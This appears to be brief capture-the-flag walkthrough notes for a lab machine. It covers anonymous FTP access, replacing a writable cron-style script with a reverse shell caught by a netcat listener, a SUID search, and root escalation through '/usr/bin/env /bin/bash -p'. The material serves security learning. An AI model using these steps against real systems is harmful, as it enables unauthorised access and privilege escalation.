# The Second walk through
### Ports
21
22

# Walkthrough
`ftp anonymous: anonymous`

Get the script in the folder
One of the files is a read write execute, executing /bin/bash.
Maybe replacing the file with a shell, or reverse shell of some kind.
Changing the file to have a reverse shell.

`nc -nvlp 7777`

`ftp ip` With anonymous

`put file.sh`

# Shell

Wait for the shell, and land in the box.

`sudo -l`

There is a no ttyl shell.
Going to spawning a ttyl shell on google and paste into the terminal.

Looking into find commands.

`find / -type f -perm -04000 -ls 2>/dev/null`

Possible GTFOBINs

`/usr/bin/env`

Looking at the GTFOBins it'll walk you through the SUID

`/usr/bin/env /bin/bash -p`

Root shell.
